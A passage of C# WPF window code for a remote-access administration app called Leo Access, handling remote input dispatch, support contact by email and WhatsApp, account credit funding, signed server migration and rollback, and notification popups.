                Text: text));
            return;
        }
        if (!down && _textInputKeys.Remove(vk))
            return;
        await DispatchInputSafeAsync(new RemoteInputEventDto(
            sid,
            0,
            down ? RemoteInputEventKind.KeyDown : RemoteInputEventKind.KeyUp,
            VirtualKeyCode: vk,
            Modifiers: ReadCurrentModifiers(),
            SentAtUtc: DateTimeOffset.UtcNow));
    }

    private async Task DispatchInputSafeAsync(RemoteInputEventDto evt)
    {
        try
        {
            await _sessionClient.SendRemoteInputAsync(evt);
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
            if (ex.Message.Contains("denied", StringComparison.OrdinalIgnoreCase) || ex.Message.Contains("revoked", StringComparison.OrdinalIgnoreCase))
            {
                _autoInputBlocked = true;
                await StopRemoteControlAsync(sendReleaseAll: false, ex.Message, silent: true);
            }
        }
    }

    private static RemoteMouseButton MapWpfMouseButton(MouseButton button) =>
        button switch
        {
            MouseButton.Left => RemoteMouseButton.Left,
            MouseButton.Right => RemoteMouseButton.Right,
            MouseButton.Middle => RemoteMouseButton.Middle,
            MouseButton.XButton1 => RemoteMouseButton.XButton1,
            MouseButton.XButton2 => RemoteMouseButton.XButton2,
            _ => RemoteMouseButton.None
        };

    private (string Username, string UserId, string Email) GetMailIdentity()
    {
        var username = AccountIdentity.DisplayUsername(
            _sessionClient.SignedInUsername
            ?? _sessionClient.SignedInDisplayName
            ?? _sessionClient.SignedInEmail
            ?? "USER");
        var userId = string.IsNullOrWhiteSpace(_sessionClient.SignedInAccountId)
            ? (_sessionClient.SignedInUserId?.ToString() ?? "Unknown")
            : _sessionClient.SignedInAccountId!;
        var email = AccountIdentity.DisplayEmail(_sessionClient.SignedInEmail) ?? "Unknown";
        return (username, userId, email);
    }

    private void OpenSupportMailto(string subject, string body, string? recipient = null)
    {
        var address = string.IsNullOrWhiteSpace(recipient)
            ? "Leoaccess.online@gmail.com"
            : recipient.Trim();
        var url = $"mailto:{address}?subject={Uri.EscapeDataString(subject)}&body={Uri.EscapeDataString(body)}";
        try
        {
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(url) { UseShellExecute = true });
            SetActivityStatus("Email request opened in your default mail application.");
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError($"Could not open the email application: {ex.Message}. Copy the Administrator email manually.");
        }
    }

    private void CopySupportEmail(string subject, string body)
    {
        var text = $"To: Leoaccess.online@gmail.com{Environment.NewLine}Subject: {subject}{Environment.NewLine}{Environment.NewLine}{body}";
        _clipboardService.SetText(text);
        SetActivityStatus("Email details copied to the clipboard.");
    }

    private void FundWalletButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => FundWalletButton_ClickCoreAsync(sender, e), "FundWalletButton_Click");

    private async Task FundWalletButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var identity = GetMailIdentity();
        var username = string.IsNullOrWhiteSpace(_sessionClient.SignedInUsername)
            ? identity.Username
            : _sessionClient.SignedInUsername!;
        var contact = await _sessionClient.GetAdministratorContactAsync()
            ?? new LeoAccess.Contracts.Configuration.AdministratorContactDto(
                "Leoaccess.online@gmail.com", string.Empty);
        var dialog = new TopUpDialog(username, _sessionClient.SignedInAccountId, _clipboardService, contact) { Owner = this };
        dialog.ShowDialog();
    }

    private void ContactAdminButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ContactAdminButton_ClickCoreAsync(sender, e), "ContactAdminButton_Click");

    private async Task ContactAdminButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var identity = GetMailIdentity();
        var contact = await _sessionClient.GetAdministratorContactAsync();
        var adminEmail = contact?.Email;
        if (string.IsNullOrWhiteSpace(adminEmail))
            adminEmail = "Leoaccess.online@gmail.com";
        var subject = $"Need Admin Support \u2013 {identity.Username}";
        var body =
            $"Username: {identity.Username}{Environment.NewLine}" +
            $"User ID: {identity.UserId}{Environment.NewLine}" +
            $"Account email: {identity.Email}{Environment.NewLine}{Environment.NewLine}" +
            $"Message:{Environment.NewLine}{Environment.NewLine}";
        OpenSupportMailto(subject, body, adminEmail);
    }

    private void AuthActivationEmailButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => AuthActivationEmailButton_ClickCoreAsync(sender, e), "AuthActivationEmailButton_Click");

    private async Task AuthActivationEmailButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var contact = await _sessionClient.GetAdministratorContactAsync(_configStore.Load().BackendBaseUrl);
        var email = string.IsNullOrWhiteSpace(contact?.Email)
            ? "Leoaccess.online@gmail.com"
            : contact.Email;
        var subject = "New Leo Access Account Activation Key";
        var body =
            $"Username: {AuthRegUsernameBox.Text.Trim()}{Environment.NewLine}" +
            $"Email: {AuthRegEmailBox.Text.Trim()}{Environment.NewLine}{Environment.NewLine}" +
            $"Please send an activation key for this account.";
        OpenSupportMailto(subject, body, email);
    }

    private void AuthActivationWhatsAppButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => AuthActivationWhatsAppButton_ClickCoreAsync(sender, e), "AuthActivationWhatsAppButton_Click");

    private async Task AuthActivationWhatsAppButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var contact = await _sessionClient.GetAdministratorContactAsync(_configStore.Load().BackendBaseUrl);
        var digits = new string((contact?.WhatsAppNumber ?? string.Empty).Where(char.IsDigit).ToArray());
        if (string.IsNullOrWhiteSpace(digits))
        {
            AuthActivationStatusText.Text = "The administrator has not configured WhatsApp yet. Use Email Admin.";
            AuthActivationStatusText.Foreground = (Brush)FindResource("MutedTextBrush");
            AuthActivationStatusText.Visibility = Visibility.Visible;
            return;
        }

        var text =
            $"Hello Administrator, please send a Leo Access activation key.{Environment.NewLine}" +
            $"Username: {AuthRegUsernameBox.Text.Trim()}{Environment.NewLine}" +
            $"Email: {AuthRegEmailBox.Text.Trim()}";
        try
        {
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(
                $"https://wa.me/{digits}?text={Uri.EscapeDataString(text)}")
            {
                UseShellExecute = true
            });
        }
        catch (Exception ex)
        {
            AuthActivationStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            AuthActivationStatusText.Foreground = (Brush)FindResource("DangerBrush");
            AuthActivationStatusText.Visibility = Visibility.Visible;
        }
    }

    private void ContactAdminWhatsAppButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ContactAdminWhatsAppButton_ClickCoreAsync(sender, e), "ContactAdminWhatsAppButton_Click");

    private async Task ContactAdminWhatsAppButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var contact = await _sessionClient.GetAdministratorContactAsync();
        var digits = new string((contact?.WhatsAppNumber ?? string.Empty).Where(char.IsDigit).ToArray());
        if (string.IsNullOrWhiteSpace(digits))
        {
            ShowTopNotification(
                "The primary administrator has not configured a WhatsApp number yet.",
                TopNotificationKind.Info);
            return;
        }

        var identity = GetMailIdentity();
        var text =
            $"Hello Administrator, this is {identity.Username}.{Environment.NewLine}" +
            $"User ID: {identity.UserId}{Environment.NewLine}" +
            $"Account email: {identity.Email}{Environment.NewLine}{Environment.NewLine}" +
            $"Message:";
        try
        {
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(
                $"https://wa.me/{digits}?text={Uri.EscapeDataString(text)}")
            {
                UseShellExecute = true
            });
        }
        catch (Exception ex)
        {
            ShowTopNotification(UserFriendlyErrorMapper.ToFriendlyMessage(ex), TopNotificationKind.Error);
        }
    }

    private void CopyContactAdminEmailButton_Click(object sender, RoutedEventArgs e)
    {
        var identity = GetMailIdentity();
        var subject = $"Need Admin Support \u2013 {identity.Username}";
        var body =
            $"Username: {identity.Username}{Environment.NewLine}" +
            $"User ID: {identity.UserId}{Environment.NewLine}" +
            $"Account email: {identity.Email}{Environment.NewLine}{Environment.NewLine}" +
            $"Message:{Environment.NewLine}{Environment.NewLine}";
        CopySupportEmail(subject, body);
    }

    private void AdminConnectControllerHostButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => AdminConnectControllerHostButton_ClickCoreAsync(sender, e), "AdminConnectControllerHostButton_Click");

    private async Task AdminConnectControllerHostButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (SelectedUserHostsList.SelectedItem is not DeviceDto host)
            return;
        await StartRemoteSessionAsync(host);
    }

    private void AdminRevokeControllerHostButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => AdminRevokeControllerHostButton_ClickCoreAsync(sender, e), "AdminRevokeControllerHostButton_Click");

    private async Task AdminRevokeControllerHostButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (SelectedUserHostsList.SelectedItem is not DeviceDto host)
            return;
        try
        {
            await _adminVm.RevokeDeviceAsync(host.Id);
            if (UsersList.SelectedItem is UserDto u)
                await _adminVm.LoadControllerAccountDetailsAsync(u.Id);
        }
        catch (OperationCanceledException)
        {
            SetActivityStatus("Host revocation cancelled.");
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void IssueCreditsButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => IssueCreditsButton_ClickCoreAsync(sender, e), "IssueCreditsButton_Click");

    private async Task IssueCreditsButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (UsersList.SelectedItem is not UserDto u)
        {
            ShowTemporaryGlobalError("Select an account first.");
            return;
        }
        if (!int.TryParse(FundAmountBox.Text.Trim(), out var qty)
            || qty is < 5 or > 100
            || qty % 5 != 0)
        {
            ShowTemporaryGlobalError("Enter a Leon amount in increments of 5, from 5 to 100.");
            return;
        }

        var current = u.HostCreditBalance;
        var newBalance = current + qty;
        if (!_confirmationService.Confirm(
                "Fund Account",
                $"Account: {AccountIdentity.DisplayUsername(u.Username)}\nEmail: {u.Email}\nCurrent balance: \u264C {current}\nAmount to add: +{qty} Leon\nNew balance: \u264C {newBalance}\n\nProceed?",
                isDestructive: false))
            return;

        var reason = "Administrator Leon funding";
        _pendingFundingIdempotencyKey ??= Guid.NewGuid().ToString("N");
        FundAccountButton.IsEnabled = false;
        try
        {
            var result = await _adminVm.IssueHostCreditsAsync(u.Id, qty, reason, _pendingFundingIdempotencyKey);
            _pendingFundingIdempotencyKey = null;
            FundAmountBox.Text = "5";
            UserActionStatusText.Text = result.EmailNotificationSent
                ? $"Funded {AccountIdentity.DisplayUsername(u.Username)}: +{qty} Leon. New balance \u264C {result.NewBalance}. Confirmation email delivered."
                : $"Funded {AccountIdentity.DisplayUsername(u.Username)}: +{qty} Leon. New balance \u264C {result.NewBalance}. Email delivery was not confirmed.";
            await RefreshSelectedAccountAsync(u.Id);
            SyncChromeFromViewModel();
        }
        catch (Exception ex)
        {
            ShowTemporaryGlobalError(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
        finally
        {
            FundAccountButton.IsEnabled = true;
        }
    }

    private void SetMigrationResult(string message, bool success)
    {
        MigrationResultText.Text = message;
        MigrationResultText.Foreground = (Brush)FindResource(success ? "SuccessBrush" : "DangerBrush");
    }

    private async Task StageServerMigrationAsync(string url)
    {
        MigrationProgressBar.Visibility = Visibility.Visible;
        MigrationTestButton.IsEnabled = false;
        SetMigrationResult("Staging the signed replacement server configuration...", true);
        try
        {
            var status = await _adminVm.StageServerMigrationAsync(url, "Administrator confirmed replacement server");
            SetMigrationResult(
                $"Staging succeeded. Replacement URL: {status.ReplacementBackendBaseUrl} (config v{status.ConfigVersion}). " +
                "The active server stays live until cutover. Confirm activation when ready.",
                true);

            if (!_confirmationService.Confirm(
                    "Activate Signed Cutover",
                    "The replacement server is staged. Activate the signed cutover now?",
                    isDestructive: false))
            {
                return;
            }

            var active = await _adminVm.CommitServerMigrationAsync("Administrator confirmed signed cutover");
            SetMigrationResult(
                $"Migration complete. Active endpoint: {active.CurrentBackendBaseUrl} (signed config v{active.ConfigVersion}). " +
                "Use Back to Server to continue, or close this page.",
                true);
            SyncChromeFromViewModel();
        }
        catch (Exception ex)
        {
            SetMigrationResult(UserFriendlyErrorMapper.ToFriendlyMessage(ex), false);
        }
        finally
        {
            MigrationProgressBar.Visibility = Visibility.Collapsed;
            MigrationTestButton.IsEnabled = true;
        }
    }

    private void MigrationTestButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => MigrationTestButton_ClickCoreAsync(sender, e), "MigrationTestButton_Click");

    private async Task MigrationTestButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var url = MigrationTargetUrlBox.Text.Trim();
        if (string.IsNullOrWhiteSpace(url))
        {
            SetMigrationResult("Enter a replacement HTTPS server URL first.", false);
            return;
        }

        MigrationProgressBar.Visibility = Visibility.Visible;
        MigrationTestButton.IsEnabled = false;
        SetMigrationResult("Testing the replacement server...", true);
        try
        {
            var res = await _adminVm.TestServerEndpointAsync(url);
            var ok = res.Reachable && res.HealthOk && res.AuthStatusOk;
            if (!ok)
            {
                SetMigrationResult(
                    $"Replacement server test failed. Reachable={res.Reachable}, Health={res.HealthOk}, Auth={res.AuthStatusOk}. {res.Message}",
                    false);
                return;
            }

            SetMigrationResult(
                $"Replacement server is healthy (version {res.RemoteVersion ?? "unknown"}, authentication OK).",
                true);
            if (!_confirmationService.Confirm(
                    "Stage Server Migration",
                    "The replacement server passed the test. Proceed with staging the signed migration?",
                    isDestructive: false))
            {
                return;
            }

            MigrationProgressBar.Visibility = Visibility.Visible;
            MigrationTestButton.IsEnabled = false;
            await StageServerMigrationAsync(url);
        }
        catch (Exception ex)
        {
            SetMigrationResult(UserFriendlyErrorMapper.ToFriendlyMessage(ex), false);
        }
        finally
        {
            MigrationProgressBar.Visibility = Visibility.Collapsed;
            MigrationTestButton.IsEnabled = true;
        }
    }

    private void MigrationStageButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => MigrationStageButton_ClickCoreAsync(sender, e), "MigrationStageButton_Click");

    private async Task MigrationStageButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var url = MigrationTargetUrlBox.Text.Trim();
        if (string.IsNullOrWhiteSpace(url))
        {
            SetMigrationResult("Enter a replacement HTTPS server URL before staging.", false);
            return;
        }
        await StageServerMigrationAsync(url);
    }

    private void MigrationCommitButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => MigrationCommitButton_ClickCoreAsync(sender, e), "MigrationCommitButton_Click");

    private async Task MigrationCommitButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        MigrationProgressBar.Visibility = Visibility.Visible;
        MigrationCommitButton.IsEnabled = false;
        try
        {
            var status = await _adminVm.CommitServerMigrationAsync("Administrator confirmed signed cutover");
            SetMigrationResult($"Active endpoint switched to {status.CurrentBackendBaseUrl} (signed config v{status.ConfigVersion}).", true);
            SyncChromeFromViewModel();
        }
        catch (Exception ex)
        {
            SetMigrationResult(UserFriendlyErrorMapper.ToFriendlyMessage(ex), false);
        }
        finally
        {
            MigrationProgressBar.Visibility = Visibility.Collapsed;
            MigrationCommitButton.IsEnabled = true;
        }
    }

    private void MigrationRollbackButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => MigrationRollbackButton_ClickCoreAsync(sender, e), "MigrationRollbackButton_Click");

    private async Task MigrationRollbackButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (!_confirmationService.Confirm(
            "Rollback Server Migration",
            "Roll back server configuration to the previous endpoint? Signed rollback updates will be issued to Users and Hosts.",
            isDestructive: true))
        {
            return;
        }

        MigrationRollbackButton.IsEnabled = false;
        MigrationProgressBar.Visibility = Visibility.Visible;
        try
        {
            var status = await _adminVm.RollbackServerMigrationAsync("Administrator confirmed rollback");
            SetMigrationResult($"Rolled back to {status.CurrentBackendBaseUrl} (v{status.ConfigVersion}, Status={status.MigrationStatus}).", true);
            SyncChromeFromViewModel();
        }
        catch (Exception ex)
        {
            SetMigrationResult(UserFriendlyErrorMapper.ToFriendlyMessage(ex), false);
        }
        finally
        {
            MigrationProgressBar.Visibility = Visibility.Collapsed;
            MigrationRollbackButton.IsEnabled = true;
        }
    }

    private void OpenServerSettingsButton_Click(object sender, RoutedEventArgs e)
    {
        if (!_adminVm.IsAdmin || !_sessionClient.SignedInIsPrimaryAdministrator)
            return;
        // Claims the Settings subpage before navigation so NavigateToSection keeps it open.
        _serverSettingsPageOpen = true;
        _serverMigrationPageOpen = false;
        if (_adminVm.CurrentSection != AdminNavSection.Settings)
            NavigateToSection(AdminNavSection.Settings);
        SettingsPageHeadingText.Text = "Server";
        SettingsHomePanel.Visibility = Visibility.Collapsed;
        ServerMigrationSection.Visibility = Visibility.Collapsed;
        ServerSettingsSection.Visibility = Visibility.Visible;
        AdminDiagnosticsCard.Visibility = Visibility.Collapsed;
        EmailConfigurationCard.Visibility = Visibility.Collapsed;
        _ = RefreshStorageDashboardAsync(forceRefresh: true);
    }

    private void ServerSettingsBackButton_Click(object sender, RoutedEventArgs e)
    {
        _serverSettingsPageOpen = false;
        _serverMigrationPageOpen = false;
        SettingsPageHeadingText.Text = "Settings";
        ServerMigrationSection.Visibility = Visibility.Collapsed;
        ServerSettingsSection.Visibility = Visibility.Collapsed;
        SettingsHomePanel.Visibility = Visibility.Visible;
        AdminDiagnosticsCard.Visibility = _adminVm.IsAdmin ? Visibility.Visible : Visibility.Collapsed;
        EmailConfigurationCard.Visibility = _adminVm.IsAdmin ? Visibility.Visible : Visibility.Collapsed;
    }

    private void OpenServerMigrationButton_Click(object sender, RoutedEventArgs e)
    {
        if (!_adminVm.IsAdmin || !_sessionClient.SignedInIsPrimaryAdministrator)
            return;
        _serverSettingsPageOpen = false;
        _serverMigrationPageOpen = true;
        SettingsPageHeadingText.Text = "Server Migration";
        ServerSettingsSection.Visibility = Visibility.Collapsed;
        ServerMigrationSection.Visibility = Visibility.Visible;
        AdminDiagnosticsCard.Visibility = Visibility.Collapsed;
        EmailConfigurationCard.Visibility = Visibility.Collapsed;
        SyncChromeFromViewModel();
    }

    private void ServerMigrationBackButton_Click(object sender, RoutedEventArgs e)
    {
        _serverSettingsPageOpen = true;
        _serverMigrationPageOpen = false;
        SettingsPageHeadingText.Text = "Server";
        SettingsHomePanel.Visibility = Visibility.Collapsed;
        ServerMigrationSection.Visibility = Visibility.Collapsed;
        ServerSettingsSection.Visibility = Visibility.Visible;
        AdminDiagnosticsCard.Visibility = Visibility.Collapsed;
        EmailConfigurationCard.Visibility = Visibility.Collapsed;
    }

    private void EvaluatePortableInstallPrompt()
    {
        try
        {
            var installed = ControllerSelfInstaller.IsRunningFromInstalledLocation();
            var visibility = installed ? Visibility.Collapsed : Visibility.Visible;
            InstallToSystemCard.Visibility = visibility;
            SettingsInstallToSystemButton.Visibility = visibility;
        }
        catch
        {
            InstallToSystemCard.Visibility = Visibility.Collapsed;
            SettingsInstallToSystemButton.Visibility = Visibility.Collapsed;
        }
    }

    private void InstallToSystemButton_Click(object sender, RoutedEventArgs e)
    {
        InstallToSystemButton.IsEnabled = false;
        SettingsInstallToSystemButton.IsEnabled = false;
        try
        {
            var result = ControllerSelfInstaller.InstallOrLaunchSetup();
            InstallToSystemStatusText.Text = result.Message;
            SetActivityStatus(result.Message);
            if (result.Success && !result.LaunchedExternalInstaller)
            {
                InstallToSystemCard.Visibility = Visibility.Collapsed;
                SettingsInstallToSystemButton.Visibility = Visibility.Collapsed;
            }
        }
        catch (Exception ex)
        {
            var friendly = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            InstallToSystemStatusText.Text = friendly;
            ShowTemporaryGlobalError(friendly);
        }
        finally
        {
            InstallToSystemButton.IsEnabled = true;
            SettingsInstallToSystemButton.IsEnabled = true;
        }
    }

    private static RemoteInputModifiers ReadCurrentModifiers()
    {
        var mods = RemoteInputModifiers.None;
        if (Keyboard.Modifiers.HasFlag(ModifierKeys.Shift)) mods |= RemoteInputModifiers.Shift;
        if (Keyboard.Modifiers.HasFlag(ModifierKeys.Control)) mods |= RemoteInputModifiers.Control;
        if (Keyboard.Modifiers.HasFlag(ModifierKeys.Alt)) mods |= RemoteInputModifiers.Alt;
        if (Keyboard.Modifiers.HasFlag(ModifierKeys.Windows)) mods |= RemoteInputModifiers.Meta;
        return mods;
    }

    private void OpenPermissionsForDevice(Guid deviceId)
    {
        NavigateToSection(AdminNavSection.Devices);
        var device = _adminVm.FilteredDevices.FirstOrDefault(d => d.Id == deviceId)
            ?? _adminVm.AllDevices.FirstOrDefault(d => d.Id == deviceId);
        if (device is not null)
            DevicesList.SelectedItem = device;
        LoadHostPermissionEditor(device, force: true);
        Dispatcher.BeginInvoke(() => HostPermissionEditor.BringIntoView(),
            DispatcherPriority.Background);
    }

    private void HostCreditBadgeBorder_MouseLeftButtonUp(object sender, MouseButtonEventArgs e)
    {
        NavigateToSection(AdminNavSection.Overview);
        Dispatcher.BeginInvoke(() => ControllerCreditWalletCard.BringIntoView(),
            DispatcherPriority.Background);
    }

    private void NotificationBellButton_Click(object sender, RoutedEventArgs e)
    {
        NotificationDetailPopup.IsOpen = false;
        NotificationPopup.IsOpen = !NotificationPopup.IsOpen;
    }

    private void NotificationOpenButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => NotificationOpenButton_ClickCoreAsync(sender, e), "NotificationOpenButton_Click");

    private async Task NotificationOpenButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if ((sender as FrameworkElement)?.DataContext is UserNotificationDto notification)
            await OpenNotificationDetailAsync(notification);
    }

    private void NotificationDetailCloseButton_Click(object sender, RoutedEventArgs e)
        => NotificationDetailPopup.IsOpen = false;

    private async Task OpenNotificationDetailAsync(UserNotificationDto notification)
    {
        try
        {
            if (!notification.IsRead)
                await _adminVm.MarkNotificationReadAsync(notification.Id);
        }
        catch
        {
            // Showing the message is still useful if the read marker fails.
        }

        NotificationPopup.IsOpen = false;
        NotificationDetailPopup.IsOpen = false;
        SyncChromeFromViewModel();

        if (string.Equals(notification.ActionKey, "updates", StringComparison.OrdinalIgnoreCase)
            || string.Equals(notification.EventType, NotificationEventTypes.SoftwareUpdate, StringComparison.OrdinalIgnoreCase))
        {
            NavigateToSoftwareUpdates();
            return;
        }

        NotificationDetailTitleText.Text = notification.Title;
        NotificationDetailMessageText.Text = notification.Message;
        NotificationDetailMetaText.Text = DisplayTime.Format(notification.CreatedAt, "dddd, dd MMMM yyyy 'at' HH:mm");
        NotificationDetailPopup.IsOpen = true;
    }

    private void MarkAllNotificationsReadButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => MarkAllNotificationsReadButton_ClickCoreAsync(sender, e), "MarkAllNotificationsReadButton_Click");

    private async Task MarkAllNotificationsReadButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        try
        {
            await _adminVm.MarkAllNotificationsReadAsync();
            SyncChromeFromViewModel();
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void NotificationsList_MouseDoubleClick(object sender, MouseButtonEventArgs e)
        => _ = RunUiActionAsync(() => NotificationsList_MouseDoubleClickCoreAsync(sender, e), "NotificationsList_MouseDoubleClick");

    private async Task NotificationsList_MouseDoubleClickCoreAsync(object sender, MouseButtonEventArgs e)
    {
        if (FindVisualParent<ListBoxItem>(e.OriginalSource as DependencyObject) is null)
            return;
        if (NotificationsList.SelectedItem is UserNotificationDto notification)
            await OpenNotificationDetailAsync(notification);
    }

    private void NotificationPopup_Closed(object? sender, EventArgs e)
    {
        NotificationsList?.UnselectAll();
        _selectedNotificationKey = null;
        _selectedNotificationIndex = -1;
    }

    private void NotificationsList_PreviewMouseLeftButtonDown(object sender, MouseButtonEventArgs e)
    {
        if (e.OriginalSource is DependencyObject source
            && FindVisualParent<ListBoxItem>(source) is null)
        {
            NotificationsList.UnselectAll();
            _selectedNotificationKey = null;
            _selectedNotificationIndex = -1;
        }
    }

    private void NotificationsList_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (NotificationsList.SelectedItem is UserNotificationDto notification)
        {
            _selectedNotificationKey = notification.Id.ToString("N");
            _selectedNotificationIndex = NotificationsList.SelectedIndex;
        }
    }

    internal async Task<string> TestEmailDesignerAsync()
    {
        await Dispatcher.Yield(DispatcherPriority.ApplicationIdle);
        AuthShellGrid.Visibility = Visibility.Collapsed;
        AuthenticatedShellGrid.Visibility = Visibility.Visible;
        EmailConfigurationView.Visibility = Visibility.Collapsed;
        EmailNotificationsView.Visibility = Visibility.Visible;
        await EnsureEmailDesignerAsync();
        await Task.WhenAny(_emailDesignerReadySignal.Task, Task.Delay(TimeSpan.FromSeconds(10)));
        if (!_emailDesignerReady)
        {
            var overlayErr = (EmailDesignerLoadingOverlay.Child as TextBlock)?.Text ?? "(spinner)";
            var bannerErr = GlobalErrorBanner.Visibility == Visibility.Visible ? GlobalErrorText.Text : "(none)";
            return $"timeout|hasCore={EmailDesignerWebView.CoreWebView2 is not null}|overlay={overlayErr}|banner={bannerErr}";
        }
        var title = await EmailDesignerWebView.ExecuteScriptAsync("document.title");
        return $"ready:{title}";
    }
}




